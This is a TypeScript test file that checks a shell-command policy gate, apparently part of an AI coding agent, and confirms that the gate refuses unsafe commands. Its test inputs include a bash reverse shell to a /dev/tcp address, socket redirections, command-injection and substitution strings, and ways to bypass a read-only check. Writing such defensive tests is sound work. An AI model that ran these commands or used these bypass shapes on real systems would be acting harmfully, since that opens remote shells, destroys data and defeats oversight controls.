// SPDX-License-Identifier: AGPL-3.0-only
// V7: the command gate fails closed on the shapes an attacker (or a confused model) would try.
import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { Policy, applyMode } from "../src/policy.ts";
import { classify, readonlyCommand } from "../src/readonly.ts";

const RO = (c: string) => readonlyCommand(c);

describe("read-only classifier (plan mode auto-allow) fails closed", () => {
  it("substitution, process substitution, heredocs, backticks, expansion and groups are never read-only", () => {
    for (const c of ["ls `id`", "ls $(id)", "ls \"$(id)\"", "cat <(id)", "ls >(cat)", "cat <<EOF\nx\nEOF", "cat <<< x", "ls $'a'", "echo ${HOME}", "echo $HOME", "ls {a,b}", "(ls)", "{ ls; }", "ls &", "ls ;; ls", "ls\n&& rm x", "ls\nrm x", "ls; rm x", "ls && rm x", "ls || rm x", "ls | sh", "ls |& sh", "ls | xargs rm", "FOO=1 ls", "A=$(id) ls", "command ls", "builtin ls", "exec ls", "env ls", "time ls", "nohup ls", "'ls'  x; rm", "ls\\\n; rm x"]) assert.equal(RO(c), false, JSON.stringify(c));
  });
  it("newline, CR and other control characters are refused; a comment cannot hide a second command", () => {
    for (const c of ["ls\rrm x", "ls\x00", "ls\x1b[2J", "ls\x0brm", "ls\x7f", "ls # x\nrm x"]) assert.equal(RO(c), false, JSON.stringify(c));
    assert.equal(RO("ls # all of this; rm -rf x is a comment"), true);
  });
  it("redirections other than /dev/null and fd dups are refused; /dev/tcp and /dev/udp are not a file read", () => {
    for (const c of ["ls > f", "ls >> f", "ls &> f", "ls >| f", "ls <> f", "ls 2> f", "cat < /dev/tcp/203.0.113.9/80", "cat </dev/udp/203.0.113.9/53", "cat < '/dev/tcp/h/1'", "cat <&3", "ls >&-", "ls > /dev/null/../x"]) assert.equal(RO(c), false, c);
    for (const c of ["ls > /dev/null", "ls 2>&1", "cat < README.md", "cat < /dev/null"]) assert.equal(RO(c), true, c);
  });
  it("programs that run, write or print secrets through an option are refused", () => {
    for (const c of ["find . -exec rm {} +", "find . -delete", "find . -fprint f", "sort -o f x", "sort --output=f x", "tree -o f", "git log --output=f", "git -c core.pager=sh log", "git grep -O'sh -c id' x", "git grep -Osh x", "git grep --open-files-in-pager=sh x", "git grep --open=sh x", "git diff --ext-diff", "sed -i s/a/b/ f", "sed 's/a/b/w x' f", "sed -n '1e id' f", "awk 'BEGIN{system(\"id\")}'", "awk '{print > \"f\"}'", "awk 'BEGIN{print ENVIRON[\"HOME\"]}'", "jq -n env", "jq -n '$ENV'", "rg --pre sh x", "fd -x sh", "tail -f x", "date -s x", "uniq a b", "xargs ls", "tee f", "less x", "man ls", "python3 x.py", "ssh h", "curl x"]) assert.equal(RO(c), false, c);
  });
  it("unicode lookalikes and oversized input are not read-only", () => {
    for (const c of ["ｌs", "ls -la", "cat​ x", "ｇit status", "git status", "ls " + "a".repeat(4001), "echo " + "é".repeat(4000)]) assert.equal(RO(c), false, JSON.stringify(c).slice(0, 40));
    assert.match(classify("ｌs").reason, /not a known read-only program/);
  });
  it("ordinary reads still pass", () => {
    for (const c of ["ls -la", "cat README.md | head -5", "git log --oneline | head", "git grep -n x", "git diff -p", "grep -rn 'a b' src", "rg foo src | wc -l", "jq .a package.json", "jq . env.json", "awk '{print $1}' f", "sed -n 1,5p f", "find . -name '*.ts'", "pwd; ls", "cd src && ls"]) assert.equal(RO(c), true, c);
  });
});

describe("Policy: network through bash's own sockets asks like curl", () => {
  const p = new Policy({ workspace: "/w", agentDir: "/h/.eri/agent", fullAccess: true, writeOutside: "ask", denyAsAsk: true });
  it("/dev/tcp and /dev/udp redirections are a network tool", () => {
    for (const c of ["echo x > /dev/tcp/203.0.113.9/80", "exec 3<>/dev/tcp/203.0.113.9/80", "bash -i >& /dev/tcp/203.0.113.9/80 0>&1", "cat < /dev/udp/203.0.113.9/53"]) {
      const d = p.decide("bash", { command: c });
      assert.equal(d.action, "ask", c);
      assert.equal(d.reason, "network tool", c);
    }
    assert.equal(p.decide("bash", { command: "ls > /dev/null 2>&1" }).action, "allow");
  });
  it("Plan mode never turns a network ask into an allow, even when the text looks like a read", () => {
    const d = p.decide("bash", { command: "cat < /dev/tcp/203.0.113.9/80" });
    assert.equal(applyMode(d, "plan", "bash", { command: "cat < /dev/tcp/203.0.113.9/80" }).action, "ask");
  });
});
